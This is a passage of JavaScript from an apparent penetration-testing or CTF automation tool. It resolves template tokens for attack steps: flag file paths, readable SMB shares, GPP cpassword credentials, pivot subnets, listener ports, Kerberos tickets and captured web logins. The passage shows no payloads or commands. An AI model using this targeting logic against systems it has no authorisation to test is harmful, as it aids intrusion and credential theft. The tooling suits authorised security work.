      : { names: ['local.txt', 'user.txt', 'proof.txt', 'root.txt'], slots: { 'local.txt': 'local', 'user.txt': 'local', 'proof.txt': 'root', 'root.txt': 'root' } };
    if (!ctx.flag_inames_linux && OBOL.profile && OBOL.profile.linuxInameExpr) ctx.flag_inames_linux = OBOL.profile.linuxInameExpr(fc.names);
    if (!ctx.flag_names_windows && OBOL.profile && OBOL.profile.windowsNameList) ctx.flag_names_windows = OBOL.profile.windowsNameList(fc.names);

      // Per-slot flag file PATHS for the on-host capture step. Prefer a path obol actually LOCATED (a
      // nxc/smb spider, or a prior read) so step 3/4 fill with the real file, the user's Desktop, the
      // platform's own name, instead of a guessed placeholder; else a profile-aware default.
      var _flagName = function (slot) {
        var ns = fc.names || [];
        for (var i = 0; i < ns.length; i++) if ((fc.slots || {})[ns[i]] === slot) return ns[i];
        return slot === 'root' ? 'root.txt' : 'user.txt';
      };
      var _locatedPath = function (slot) {
        var kinds = [
          'objective.flag_located',
          slot === 'root' ? 'objective.root_flag' : 'objective.local_flag',
          slot === 'root' ? 'objective.flag_located_root' : 'objective.flag_located_local'
        ];
        for (var k = 0; k < kinds.length; k++) {
          var vs = scopedValues(facts, kinds[k], tgt);
          var candidates = [];
          for (var i = 0; i < vs.length; i++) {
            var v = vs[i];
            if (!v) continue;
            var p = '';
            if (typeof v === 'string') {
              p = v;
            } else if (typeof v === 'object') {
              if (v.slot && v.slot !== slot && v.slot !== (slot === 'local' ? 'user' : 'root')) continue;
              p = String(v.path || v.file || v.value || '');
            }
            if (!p) continue;
            if (/\.lnk$/i.test(p) || /[\\/](?:Recent|AppData|Temp)[\\/]/i.test(p)) continue;
            candidates.push(p);
          }
          if (candidates.length) {
            for (var c = 0; c < candidates.length; c++) {
              if (/[\\/]Desktop[\\/]/i.test(candidates[c])) return candidates[c];
            }
            return candidates[0];
          }
        }
        return '';
      };
      var _isLinux = facts && facts.has && (facts.has('foothold.linux') || facts.has('access.shell') || facts.has('os.linux'))
        && !facts.has('foothold.windows') && !facts.has('os.windows');
      var _priv = function (u) {
        var s = String(u || '').toLowerCase();
        return !s || /^(?:administrator|admin|root|system|nt authority\\system|guest|defaultaccount|krbtgt|www-data|apache|nginx|nobody|daemon|http|postgres|mysql|redis|tomcat|iis apppool|network service|local service)$/.test(s) || /^svc[-_]/i.test(s) || /\$$/.test(s);
      };
      // Both flag_path_local (plus flag_smb_path_local) and flag_path_root are earned gate tokens:
      // only populated once objective.flag_located has confirmed the exact file path on the target.
      if (ctx.flag_path_local === undefined) {
        var _locL = _locatedPath('local');
        if (_locL) {
          ctx.flag_path_local = _locL;
        }
      }
      if (ctx.flag_path_local) {
        var _baseL = String(ctx.flag_path_local).split(/[\\/]/).pop();
        if (_baseL && !ctx.flag_name_local) ctx.flag_name_local = _baseL;
        if (ctx.flag_smb_path_local === undefined) {
          var _smbRel = String(ctx.flag_path_local)
            .replace(/^(?:[A-Za-z]:[\\/]+Users[\\/]+|(?:\/\/|\\\\)[^/\\]+[/\\]+Users[/\\]+)/i, '')
            .replace(/\\+/g, '/');
          if (_smbRel) ctx.flag_smb_path_local = _smbRel;
        }
      }
      if (!ctx.flag_name_local) {
        ctx.flag_name_local = _flagName('local');
      }
      if (ctx.flag_path_root === undefined) {
        var _locR = _locatedPath('root');
        if (_locR) {
          ctx.flag_path_root = _locR;
        }
      }
      if (ctx.flag_path_root) {
        var _baseR = String(ctx.flag_path_root).split(/[\\/]/).pop();
        if (_baseR && !ctx.flag_name_root) ctx.flag_name_root = _baseR;
      }
      if (!ctx.flag_name_root) {
        ctx.flag_name_root = _flagName('root');
      }
      if (ctx.staged_b64 === undefined) {
        var _stgVals = fvals('host.staged_b64');
        for (var _sbi = _stgVals.length - 1; _sbi >= 0; _sbi--) {
          if (_stgVals[_sbi] && _stgVals[_sbi].b64 && /^[A-Za-z0-9+/=]{24,}$/.test(_stgVals[_sbi].b64)) {
            ctx.staged_b64 = _stgVals[_sbi].b64;
            break;
          }
        }
      }

    // SMB share tokens: resolve the top-ranked readable share from discovered shares (smb.shares / smb.readable_share)
    // Priority order:
    //   1. Custom non-default shares (e.g. Replication, Backups, Shared, Public, Data)
    //   2. Domain policy shares (SYSVOL, NETLOGON)
    //   3. Administrative shares (C$)
    // Exclude transport noise: IPC$, PRINT$
    if (!ctx.share) {
      var allShares = [];
      fvals('smb.shares').forEach(function (v) {
        ((v && v.shares) || []).forEach(function (s) {
          var sObj = typeof s === 'string' ? { name: s } : s;
          if (sObj && (sObj.name || sObj.share)) allShares.push(Object.assign({}, sObj, { name: sObj.name || sObj.share }));
        });
      });
      fvals('smb.readable_share').forEach(function (s) {
        var sName = typeof s === 'string' ? s : (s && (s.name || s.share));
        if (sName && !allShares.some(function (x) { return x.name.toUpperCase() === String(sName).toUpperCase(); })) {
          allShares.push(Object.assign({ readable: true }, typeof s === 'object' ? s : {}, { name: String(sName) }));
        }
      });
      var BOILERPLATE = { 'IPC$': 1, 'PRINT$': 1 };
      var readableList = allShares.filter(function (s) {
        var n = (s.name || '').toUpperCase();
        var isAdminShare = (n === 'ADMIN$' || n === 'C$');
        return (s.readable === true || (!s.permission && !isAdminShare) || (s.permission && s.permission.indexOf('READ') >= 0)) && !BOILERPLATE[n];
      });
      var customList = readableList.filter(function (s) {
        var n = (s.name || '').toUpperCase();
        return ['SYSVOL', 'NETLOGON', 'ADMIN$', 'C$'].indexOf(n) < 0;
      });
      var policyList = readableList.filter(function (s) {
        var n = (s.name || '').toUpperCase();
        return n === 'SYSVOL' || n === 'NETLOGON';
      });
      var adminList = readableList.filter(function (s) {
        var n = (s.name || '').toUpperCase();
        return n === 'C$';
      });

      var chosen = (customList[0] || policyList[0] || adminList[0] || readableList[0] || {});
      if (chosen.name) ctx.share = chosen.name;
      else if (params && params.share) ctx.share = params.share;

      var candidateNames = customList.concat(policyList).map(function (s) { return s.name; });
      if (candidateNames.length) {
        ctx.shares_readable_quoted = candidateNames.map(function (n) { return '"' + String(n).replace(/(["\\$`])/g, '\\$1') + '"'; }).join(' ');
      }
    }

    // cpassword from GPP hunting facts (credential.candidate with kind: 'gpp_cpassword' or ad.gpp_cpassword)
    if (!ctx.cpassword) {
      var gppCandidates = fvals('credential.candidate').concat(fvals('ad.gpp_cpassword'));
      for (var gc = 0; gc < gppCandidates.length; gc++) {
        var gVal = gppCandidates[gc];
        if (typeof gVal === 'string' && gVal.trim()) {
          ctx.cpassword = gVal.trim();
          break;
        }
        if (gVal && typeof gVal === 'object' && (!gVal.kind || gVal.kind === 'gpp_cpassword')) {
          var gPick = (Array.isArray(gVal.values) && gVal.values[0]) || gVal.cpassword || gVal.secret || gVal.value || '';
          if (gPick) {
            ctx.cpassword = String(gPick);
            break;
          }
        }
      }
    }

    // Pivot, subnet, neighbor, resolver, and listener tokens from local-pivot / listener facts
    var subCandidates = fvals('pivot.candidate').concat(fvals('scan.local.routes')).concat(fvals('scan.local.interfaces')).concat(fvals('network.subnet_candidate')).concat(fvals('host.multihomed'));
    var routeVals = fvals('host.route');
    var tgtSlash24 = (ctx.target && /^\d{1,3}(?:\.\d{1,3}){3}$/.test(String(ctx.target))) ? String(ctx.target).replace(/\.\d+$/, '.0/24') : '';
    var allDiscoveredCidrs = [];
    subCandidates.forEach(function (sc) {
      if (!sc) return;
      if (sc.cidr) allDiscoveredCidrs.push(String(sc.cidr));
      if (sc.subnet) allDiscoveredCidrs.push(String(sc.subnet));
      if (Array.isArray(sc.subnets)) sc.subnets.forEach(function (s) { if (s) allDiscoveredCidrs.push(String(s)); });
      if (Array.isArray(sc.cidrs)) sc.cidrs.forEach(function (s) { if (s) allDiscoveredCidrs.push(String(s)); });
    });
    routeVals.forEach(function (rv) {
      if (rv && rv.dst) allDiscoveredCidrs.push(String(rv.dst));
    });
    var internalCidr = allDiscoveredCidrs.find(function (c) { return c && c !== tgtSlash24; }) || '';
    var bestCidr = internalCidr || allDiscoveredCidrs[0] || tgtSlash24 || '';
    if (bestCidr) {
      if (!ctx.subnet) ctx.subnet = bestCidr;
      if (!ctx.internal_subnet) ctx.internal_subnet = internalCidr || bestCidr;
      if (!ctx.internal_cidr) ctx.internal_cidr = internalCidr || bestCidr;
    }
    if (internalCidr && !ctx.pivot_subnet) {
      ctx.pivot_subnet = internalCidr;
    }
    var arpNeighbors = fvals('scan.local.neighbors').concat(fvals('host.arp_neighbor'));
    var arpFallbackIp = '';
    if (arpNeighbors.length) {
      var nIps = [];
      arpNeighbors.forEach(function (n) {
        if (!n) return;
        if (n.ip && nIps.indexOf(n.ip) < 0) nIps.push(n.ip);
        if (Array.isArray(n.hosts)) n.hosts.forEach(function (h) { if (h && nIps.indexOf(h) < 0) nIps.push(h); });
        if (Array.isArray(n.neighbors)) n.neighbors.forEach(function (h) { var hip = typeof h === 'string' ? h : (h && h.ip); if (hip && nIps.indexOf(hip) < 0) nIps.push(hip); });
      });
      if (nIps.length) {
        var curTgtIpStr = String(ctx.target || '').trim();
        var internalNIps = nIps.filter(function (ip) {
          var sIp = String(ip || '').trim();
          if (!sIp || sIp === curTgtIpStr || /^(?:127\.|169\.254\.|224\.|239\.|255\.|0\.)/.test(sIp)) return false;
          if (tgtSlash24 && /^\d{1,3}(?:\.\d{1,3}){3}$/.test(sIp) && sIp.replace(/\.\d+$/, '.0/24') === tgtSlash24) return false;
          return true;
        });
        arpFallbackIp = nIps.find(function (ip) {
          var sIp = String(ip || '').trim();
          return sIp && sIp !== curTgtIpStr && !/^(?:127\.|169\.254\.|224\.|239\.|255\.|0\.)/.test(sIp);
        }) || nIps[0];
        if (!ctx.internal_host && internalNIps.length) ctx.internal_host = internalNIps[0];
        if (!ctx.neighbor_hosts) ctx.neighbor_hosts = (internalNIps.length ? internalNIps : nIps).join(' ');
      }
    }
    if (!ctx.internal_host) {
      var engForPiv = (resolved && resolved.engagement) || opts.engagement || (root.OBOL && root.OBOL.store && root.OBOL.store.active && root.OBOL.store.active());
      if (engForPiv && Array.isArray(engForPiv.targets)) {
        var curTgtStr = String(ctx.target || '').trim();
        for (var pti = 0; pti < engForPiv.targets.length; pti++) {
          var ptObj = engForPiv.targets[pti];
          var ptIp = ptObj && String(ptObj.ip || ptObj.id || '').trim();
          if (ptIp && ptIp !== curTgtStr && (!tgtSlash24 || ptIp.replace(/\.\d+$/, '.0/24') !== tgtSlash24)) {
            ctx.internal_host = ptIp;
            break;
          }
        }
      }
      if (!ctx.internal_host && (internalCidr || arpFallbackIp || bestCidr)) {
        ctx.internal_host = internalCidr || arpFallbackIp || bestCidr;
      }
    }
    if (!ctx.hostname) {
      var hnFacts = fvals('blocker.name_resolution').concat(fvals('host.fqdn')).concat(fvals('host.hostname')).concat(fvals('http.redirect')).concat(fvals('ad.dc_discovered')).concat(fvals('ad.dc_candidate'));
      for (var hni = 0; hni < hnFacts.length; hni++) {
        var hnv = hnFacts[hni] || {};
        var hnCand = hnv.hostname || hnv.fqdn || hnv.host || hnv.name || '';
        if (hnCand && String(hnCand).trim()) { ctx.hostname = String(hnCand).trim(); break; }
      }
    }
    if (!ctx.dc_fqdn) {
      var dcfFacts = fvals('blocker.kerberos_spn').concat(fvals('ad.dc_discovered')).concat(fvals('ad.dc_candidate')).concat(fvals('ad.domain_controller')).concat(fvals('host.fqdn'));
      for (var dcfi = 0; dcfi < dcfFacts.length; dcfi++) {
        var dcfv = dcfFacts[dcfi] || {};
        var rawDcf = dcfv.dc_fqdn || dcfv.fqdn || dcfv.hostname || (dcfv.spn ? String(dcfv.spn).split('/')[1] : '') || '';
        if (rawDcf && String(rawDcf).indexOf('.') > 0) { ctx.dc_fqdn = String(rawDcf).trim(); break; }
      }
      if (!ctx.dc_fqdn && ctx.dc_netbios && ctx.domain && String(ctx.domain).indexOf('.') > 0) {
        ctx.dc_fqdn = String(ctx.dc_netbios).trim() + '.' + String(ctx.domain).trim();
      }
    }
    var dnsServers = fvals('scan.local.dns').concat(fvals('host.dns_server'));
    if (!ctx.dns_server) {
      var foundDns = '';
      for (var dsi = 0; dsi < dnsServers.length; dsi++) {
        var dsv = dnsServers[dsi] || {};
        if (dsv.ip) { foundDns = dsv.ip; break; }
        if (Array.isArray(dsv.servers) && dsv.servers.length) { foundDns = dsv.servers[0]; break; }
      }
      ctx.dns_server = foundDns || ctx.dc_ip || ctx.target || '';
    }
    var listenSockets = fvals('pivot.portforward_candidate').concat(fvals('scan.local.listeners')).concat(fvals('host.listen_socket')).concat(fvals('listener.open'));
    var lSockPort = '';
    function _extractPortStr(p) {
      if (p && typeof p === 'object') return String(p.port || p.local_port || p.lport || '').replace(/^.*:/, '');
      return String(p == null ? '' : p).replace(/^.*:/, '');
    }
    var allListenPorts = [];
    for (var lsi = 0; lsi < listenSockets.length; lsi++) {
      var lsv = listenSockets[lsi] || {};
      if (lsv.port || lsv.local_port) {
        var sp = _extractPortStr(lsv.port || lsv.local_port);
        if (sp && /^\d{1,5}$/.test(sp) && allListenPorts.indexOf(sp) < 0) allListenPorts.push(sp);
      }
      if (Array.isArray(lsv.ports) && lsv.ports.length) {
        var mappedPorts = lsv.ports.map(_extractPortStr).filter(function (p) { return /^\d{1,5}$/.test(p); });
        for (var mpi = 0; mpi < mappedPorts.length; mpi++) {
          if (allListenPorts.indexOf(mappedPorts[mpi]) < 0) allListenPorts.push(mappedPorts[mpi]);
        }
      }
    }
    if (allListenPorts.length) {
      var jdwpPrefPort = '';
      var jdwpListenFacts = fvals('vuln.jdwp');
      for (var jlfi = 0; jlfi < jdwpListenFacts.length; jlfi++) {
        var jlfp = jdwpListenFacts[jlfi] && (jdwpListenFacts[jlfi].port || jdwpListenFacts[jlfi].jdwp_port);
        if (jlfp && /^\d{2,5}$/.test(String(jlfp))) { jdwpPrefPort = String(jlfp); break; }
      }
      if (jdwpPrefPort && allListenPorts.indexOf(jdwpPrefPort) >= 0) {
        lSockPort = jdwpPrefPort;
      } else {
        var jdwpCand = allListenPorts.find(function (p) { return /^(?:8000|5005|8787)$/.test(p); });
        var nonStdCand = allListenPorts.find(function (p) { return !/^(?:22|80|135|139|443|445|3389|5985|5986)$/.test(p); });
        lSockPort = jdwpCand || nonStdCand || allListenPorts[0] || '';
      }
    }
    if (lSockPort) {
      if (!ctx.listener_port) ctx.listener_port = String(lSockPort);
      if (!ctx.local_port) {
        var engForPf = (resolved && resolved.engagement) || opts.engagement || (root.OBOL && root.OBOL.store && root.OBOL.store.active && root.OBOL.store.active());
        if (OBOL.ports && typeof OBOL.ports.resolvePortForwardLocalPort === 'function') {
          var pfMeta = OBOL.ports.resolvePortForwardLocalPort(engForPf, facts, Number(lSockPort), { target: tgt || ctx.target });
          ctx.local_port = (pfMeta && pfMeta.port) ? String(pfMeta.port) : String(lSockPort);
        } else {
          ctx.local_port = String(lSockPort);
        }
      }
    }
    if (!ctx.kali_user) ctx.kali_user = 'kali';

    // workspace output-directory tokens ({{scandir}} etc.) - from opts.workspace when the caller
    // supplies it (OBOL.workspace.tokens(eng)), else relative fallbacks so commands still form.
    ['root', 'scandir', 'lootdir', 'exploitdir', 'wwwdir', 'proofdir'].forEach(function (k) {
      if (ctx[k] === undefined && wsd[k] !== undefined) ctx[k] = wsd[k];
    });

    // Populate high-frequency service, web, keyfile, SPN, NFS, SNMP, module, and KeePass tokens
    function _resolveServicePort(defaultPort, factKinds, svcPattern) {
      var kIdx, vIdx, vals, pv, pNum;
      for (kIdx = 0; kIdx < factKinds.length; kIdx++) {
        vals = scopedValues(facts, factKinds[kIdx], tgt);
        if (!vals.length) vals = fvals(factKinds[kIdx]);
        for (vIdx = 0; vIdx < vals.length; vIdx++) {
          pv = vals[vIdx];
          pNum = pv && typeof pv === 'object' ? Number(pv.port) : NaN;
          if (pNum > 0 && pNum <= 65535) return String(pNum);
        }
      }
      if (svcPattern && localFactArr.length) {
        var hostPrefix = tgt ? ('host:' + String(tgt).toLowerCase()) : '';
        for (var pfIdx = 0; pfIdx < localFactArr.length; pfIdx++) {
          var pf = localFactArr[pfIdx];
          if (!pf || (pf.state && pf.state !== 'supported')) continue;
          if (hostPrefix && pf.scope && String(pf.scope).toLowerCase() !== hostPrefix && pf.scope !== 'host:target') continue;
          var pm = /^port:(\d+)$/.exec(pf.kind || '');
          if (pm && pf.value && svcPattern.test(String(pf.value.service || ''))) return pm[1];
        }
      }
      return String(defaultPort);
    }
    if (!ctx.ftp_port) ctx.ftp_port = _resolveServicePort(21, ['ftp.reachable', 'service.ftp', 'ftp.anonymous_login', 'ftp.banner'], /^ftp/i);
    if (!ctx.mssql_port) ctx.mssql_port = _resolveServicePort(1433, ['mssql.reachable', 'service.mssql', 'service.ms-sql-s', 'mssql.banner'], /^(?:ms-sql|mssql)/i);
    if (!ctx.rdp_port) ctx.rdp_port = _resolveServicePort(3389, ['rdp.reachable', 'service.rdp', 'service.ms-wbt-server'], /^(?:rdp|ms-wbt-server)/i);
    if (!ctx.ssh_port) ctx.ssh_port = _resolveServicePort(22, ['ssh.reachable', 'service.ssh', 'ssh.banner'], /^ssh/i);
    if (!ctx.service_port || !ctx.port) {
      var actGates = (opts && opts.action) ? [].concat(opts.action.requires_all || [], opts.action.requires_any || []) : [];
      var gateKinds = actGates.filter(function (gk) { return /^(?:vuln|service)\./.test(String(gk || '')); });
      if (!gateKinds.length && opts && opts.action && opts.action.id === 'mobile-mouse-rce') {
        gateKinds = ['vuln.mobile_mouse', 'service.mobile-mouse', 'service.tcpwrapped'];
      } else if (!gateKinds.length && (opts && opts.action && opts.action.id === 'wifi-mouse-rce')) {
        gateKinds = ['vuln.wifi_mouse', 'service.wifi-mouse', 'service.tcpwrapped'];
      }
      var AD_KNOWN_PORTS = { 88: 1, 135: 1, 139: 1, 389: 1, 445: 1, 636: 1, 3268: 1, 3269: 1, 5985: 1, 5986: 1 };
      var resolvedActPort = '';
      for (var gki = 0; gki < gateKinds.length && !resolvedActPort; gki++) {
        var gkName = String(gateKinds[gki] || '');
        var gkVals = scopedValues(facts, gkName, tgt);
        if (!gkVals.length) gkVals = fvals(gkName);
        for (var gvi = gkVals.length - 1; gvi >= 0; gvi--) {
          var gPort = gkVals[gvi] && Number(gkVals[gvi].port);
          if (gkName === 'service.tcpwrapped' && gPort && AD_KNOWN_PORTS[gPort]) continue;
          if (gPort > 0 && gPort <= 65535) { resolvedActPort = String(gPort); break; }
        }
      }
      if (!resolvedActPort) {
        var portGates = actGates.filter(function (gk) { return /^port:\d+$/.test(String(gk || '')); });
        for (var pgi = 0; pgi < portGates.length; pgi++) {
          if (facts && typeof facts.has === 'function' && facts.has(portGates[pgi])) {
            resolvedActPort = String(portGates[pgi]).slice(5);
            break;
          }
        }
      }
      if (resolvedActPort) {
        if (!ctx.service_port) ctx.service_port = resolvedActPort;
        if (!ctx.port) ctx.port = resolvedActPort;
      }
    }
    if (!ctx.ccache_file) {
      var krbTickets = fvals('kerberos.tickets');
      var foundCcache = '';
      for (var kti = 0; kti < krbTickets.length; kti++) {
        var ktv = krbTickets[kti] || {};
        if (ktv.ccache || ktv.file || ktv.path) { foundCcache = String(ktv.ccache || ktv.file || ktv.path); break; }
      }
      ctx.ccache_file = foundCcache || (ctx.user ? (String(ctx.user).replace(/^.*[\\/]/, '').split('@')[0] + '.ccache') : 'ticket.ccache');
    }
    if (!ctx.web_origin || !ctx.http_port || !ctx.web_port || !ctx.url) {
      var httpResps = fvals('http.response').concat(fvals('web.server')).concat(fvals('http.reachable')).concat(fvals('service.http')).concat(fvals('https.reachable')).concat(fvals('service.https'));
      var foundUrl = '', foundWebPort = '';
      for (var hri = 0; hri < httpResps.length; hri++) {
        var hv = httpResps[hri] || {};
        if (!foundUrl && (hv.url || hv.base_url)) foundUrl = String(hv.url || hv.base_url);
        if (!foundWebPort && hv.port) foundWebPort = String(hv.port);
      }
      var wo = webOrigins(facts, {
        target: tgt || ctx.target,
        defaultHost: ctx.target || ctx.hostname || '127.0.0.1',
        activities: opts.activities,
        engagement: (resolved && resolved.engagement) || opts.engagement
      });
      var primaryWo = wo && wo.primary;
      if (!ctx.web_origin && primaryWo && primaryWo.origin) ctx.web_origin = primaryWo.origin;
      if (!ctx.all_web_origins && wo && Array.isArray(wo.all) && wo.all.length) {
        ctx.all_web_origins = wo.all.map(function (w) { return w && w.origin; }).filter(Boolean).join(' ');
      }
      if (!ctx.http_port && ((wo && wo.all && wo.all.length) || foundWebPort || foundUrl)) {
        ctx.http_port = (primaryWo && primaryWo.port) ? String(primaryWo.port) : (foundWebPort || ctx.web_port || '80');
      }
      if (!ctx.web_port && (ctx.http_port || foundWebPort)) ctx.web_port = ctx.http_port || foundWebPort;
      var hasWebActionTokens = !!(opts && opts.action && (
        opts.action.pack_id === 'web_2026_09' || opts.action.pack_id === 'web_exploit_checks_2026_09' ||
        opts.action.phase === 'web' ||
        /\{\{(?:url|web_origin|all_web_origins)\}\}/.test(JSON.stringify(opts.action.commands || []))
      ));
      var hasHostWebFacts = Boolean(foundUrl || ctx.web_origin || (wo && Array.isArray(wo.all) && wo.all.length) || httpResps.length || fvals('web.title').length || fvals('web.tech').length);
      if (!ctx.url) {
        if (foundUrl) {
          ctx.url = foundUrl;
        } else if (ctx.web_origin) {
          ctx.url = ctx.web_origin;
        } else if (hasHostWebFacts || hasWebActionTokens) {
          var webHost = ctx.hostname || ctx.target || '127.0.0.1';
          var wp = ctx.web_port || ctx.http_port || '80';
          var scheme = (wp === '443' || wp === '8443' || wp === '7443' || wp === '8083' || wp === '20000') ? 'https://' : 'http://';
          var portSuffix = (wp === '80' || wp === '443') ? '' : (':' + wp);
          ctx.url = scheme + webHost + portSuffix;
        }
      }
      if (!ctx.http_port && hasWebActionTokens) ctx.http_port = '80';
      if (!ctx.web_port && hasWebActionTokens) ctx.web_port = ctx.http_port || '80';
      if (!ctx.all_web_origins && (ctx.web_origin || ctx.url)) {
        ctx.all_web_origins = ctx.web_origin || ctx.url;
      }
    }
    if (!ctx.panel_port) {
      var has8083 = (facts && typeof facts.has === 'function' && facts.has('port:8083')) || fvals('vuln.vestacp').length > 0;
      var has20000 = (facts && typeof facts.has === 'function' && facts.has('port:20000')) || fvals('vuln.usermin').length > 0;
      var has10000 = (facts && typeof facts.has === 'function' && facts.has('port:10000')) || fvals('vuln.webmin').length > 0;
      ctx.panel_port = has8083 ? '8083' : (has20000 ? '20000' : (has10000 ? '10000' : (ctx.web_port || ctx.http_port || '8083')));
    }
    if (!ctx.web_origin && ctx.panel_port && /^(?:8083|20000|10000)$/.test(String(ctx.panel_port)) && (ctx.target || ctx.hostname)) {
      ctx.web_origin = 'https://' + (ctx.target || ctx.hostname) + ':' + ctx.panel_port;
    }
    var webAuthFacts = fvals('web.authenticated').concat(fvals('web.panel_profile'));
    var valWebFacts = fvals('credential.validated').filter(function (vv) { return vv && String(vv.service || '').toLowerCase() === 'web'; });
    var allWebSess = webAuthFacts.concat(valWebFacts);
    var _cleanWebCtxVal = function (v) {
      var s = String(v || '').trim();
      return (!s || /\{[A-Za-z][A-Za-z0-9_]*\}|\{\{[^}]+\}\}|^\$\{?[A-Za-z_][A-Za-z0-9_]*\}?$/.test(s)) ? '' : s;
    };
    for (var wai = allWebSess.length - 1; wai >= 0; wai--) {
      var wsv = allWebSess[wai] || {};
      if (wsv.authenticated === false) continue;
      var wOrig = _cleanWebCtxVal(wsv.origin);
      var wVh = _cleanWebCtxVal(wsv.vhost);
      var wUsr = _cleanWebCtxVal(wsv.user);
      var wPass = _cleanWebCtxVal(wsv.password);
      var wApiS = _cleanWebCtxVal(wsv.api_style);
      if (wOrig && (!ctx.web_origin || /^(?:8083|20000|10000)$/.test(String(ctx.panel_port || '')))) ctx.web_origin = wOrig;
      if (wVh && !ctx.web_vhost) ctx.web_vhost = wVh;
      if (wUsr && !ctx.web_user) ctx.web_user = wUsr;
      if (wPass && !ctx.web_pass) ctx.web_pass = wPass;
      if (wApiS && !ctx.web_api_style) ctx.web_api_style = wApiS;
    }
    if (!ctx.web_user && ctx.user) ctx.web_user = ctx.user;
    if (!ctx.web_pass && ctx.password) ctx.web_pass = ctx.password;
    if (!ctx.web_vhosts) {
      var vhostList = [], seenVh = Object.create(null);
      var nonWebTlsPorts = Object.create(null);
      fvals('ports.open').forEach(function (ov) {
        if (!ov) return;
        var entries = Array.isArray(ov.ports) ? ov.ports : (Array.isArray(ov.entries) ? ov.entries : [ov]);
        entries.forEach(function (e) {
          if (!e || typeof e !== 'object') return;
          var ep = parseInt(e.port, 10);
          if (!ep) return;
          var esvc = String(e.service || e.name || e.product || '').toLowerCase().replace(/\?$/, '');
          if (NON_WEB_TLS_VHOST_PORTS[ep] || NON_WEB_TLS_SVC_RE.test(esvc) || NON_WEB_WIRE_SVC_RE.test(esvc)) {
            nonWebTlsPorts[ep] = 1;
          }
        });
      });
      var rawAllFacts = (resolved && Array.isArray(resolved.allScopedFacts)) ? resolved.allScopedFacts : [];
      for (var nwi = 0; nwi < rawAllFacts.length; nwi++) {
        var nwf = rawAllFacts[nwi];
        var nwm = (nwf && nwf.state === 'supported') ? /^port:(\d+)$/.exec(nwf.kind || '') : null;
        if (!nwm) continue;
        if (tgt && nwf.scope && nwf.scope !== ('host:' + tgt) && nwf.scope !== 'host:target') continue;
        var nwp = parseInt(nwm[1], 10);
        var nwSvc = nwf.value && String(nwf.value.service || nwf.value.name || '').toLowerCase().replace(/\?$/, '');
        if (nwp && (NON_WEB_TLS_VHOST_PORTS[nwp] || NON_WEB_TLS_SVC_RE.test(nwSvc) || NON_WEB_WIRE_SVC_RE.test(nwSvc))) {
          nonWebTlsPorts[nwp] = 1;
        }
      }
      function addVh(rawHost, strictTls) {
        var cn = _extractCertCnHost(rawHost);
        var s = String(cn || '').trim().replace(/^\*\./, '').replace(/^https?:\/\//i, '').replace(/[:\/].*$/, '').toLowerCase();
        if (!s || seenVh[s] || _isPoisonVhostOrCertHost(s, strictTls)) return;
        seenVh[s] = 1; vhostList.push(s);
      }
      fvals('http.redirect').forEach(function (rv) {
        ((rv && rv.locations) || [rv && (rv.location || rv.url)]).forEach(function (loc) { addVh(loc, false); });
      });
      fvals('tls.info').forEach(function (tv) {
        if (!tv || !tv.subject) return;
        var tp = parseInt(tv.port, 10);
        if (tp && (NON_WEB_TLS_VHOST_PORTS[tp] || nonWebTlsPorts[tp])) return;
        addVh(tv.subject, true);
      });
      fvals('web.vhost').forEach(function (vv) { ((vv && vv.vhosts) || [vv && vv.vhost]).forEach(function (v) { addVh(v, false); }); });
      fvals('ad.domain_known').concat(fvals('host.domain')).forEach(function (dv) { if (dv) addVh(dv.domain || dv.name, false); });
      fvals('host.hostname').forEach(function (hv) { if (hv) addVh(hv.fqdn || hv.name, false); });
      ctx.web_vhosts = vhostList.join(',');
    }
    if (!ctx.user_variants) {
      var uvList = [], seenUv = Object.create(null);
      function pushUv(u) {
        var cleanU = String(u || '').trim();
        if (!cleanU || seenUv[cleanU]) return;
        seenUv[cleanU] = 1; uvList.push(cleanU);
      }
      if (ctx.user) pushUv(ctx.user);
      var credPlainList = fvals('credential.plaintext').concat(fvals('credential.available')).concat(fvals('credential.candidate'));
      credPlainList.forEach(function (cv) {
        if (!cv) return;
        var baseU = String(cv.user || cv.username || '').trim();
        if (ctx.user && baseU && baseU.toLowerCase() !== String(ctx.user).toLowerCase()) return;
        if (baseU) pushUv(baseU);
        if (Array.isArray(cv.case_variants)) cv.case_variants.forEach(pushUv);
      });
      fvals('host.users').concat(fvals('host.user')).forEach(function (hu) {
        if (!hu) return;
        var arr = Array.isArray(hu.users) ? hu.users : [hu.user || hu.username];
        arr.forEach(function (u) {
          var su = String(u || '').trim();
          if (ctx.user && su && su.toLowerCase() === String(ctx.user).toLowerCase()) pushUv(su);
        });
        if (Array.isArray(hu.case_variants)) {
          hu.case_variants.forEach(function (cvu) {
            if (!ctx.user || String(cvu || '').toLowerCase() === String(ctx.user).toLowerCase()) pushUv(cvu);
          });
        }
      });
      ctx.user_variants = uvList.join(' ');
    }
    if (!ctx.web_path) {
      var cmFacts = fvals('web.content_map').concat(fvals('web.paths'));
      var pcWeb = (root.OBOL && root.OBOL._parserCommon) || {};
      var webPathCodes = Object.create(null);
      var rawWebPaths = [], seenRawWp = Object.create(null);
      for (var cmi = cmFacts.length - 1; cmi >= 0; cmi--) {
        var cmv = cmFacts[cmi] || {};
        if (cmv.path_codes && typeof cmv.path_codes === 'object') {
          Object.keys(cmv.path_codes).forEach(function (pk) {
            if (pk && cmv.path_codes[pk] && !webPathCodes[pk]) webPathCodes[pk] = String(cmv.path_codes[pk]);
          });
        }
        var cmPaths = (Array.isArray(cmv.interesting) && cmv.interesting.length)
          ? cmv.interesting.concat(cmv.paths || [])
          : (Array.isArray(cmv.paths) ? cmv.paths : []);
        for (var cmpi = 0; cmpi < cmPaths.length; cmpi++) {
          var cp = String(cmPaths[cmpi] || '').trim();
          if (!cp || cp === '/' || cp.charAt(0) !== '/') continue;
          if (pcWeb._isValidWebPath && !pcWeb._isValidWebPath(cp)) continue;
          if (webPathCodes[cp] && pcWeb._IGNORED_WEB_STATUS_RE && pcWeb._IGNORED_WEB_STATUS_RE.test(webPathCodes[cp])) continue;
          if (/^\/(?:index\.(?:html?|php|asp|aspx|jsp)|favicon\.ico|css|js|img|images|assets|static|fonts|icons)(?:\/|$)/i.test(cp)) continue;
          var cpLow = cp.toLowerCase();
          if (!seenRawWp[cpLow]) { seenRawWp[cpLow] = 1; rawWebPaths.push(cp); }
        }
      }
      var rankedWebPaths = pcWeb._rankWebPaths ? pcWeb._rankWebPaths(rawWebPaths, webPathCodes) : rawWebPaths;
      var non500Paths = rankedWebPaths.filter(function (rp) { return !/^5\d\d$/.test(webPathCodes[rp] || ''); });
      var candWebPaths = non500Paths.length ? non500Paths : rankedWebPaths;
      var inspectedPaths = Object.create(null);
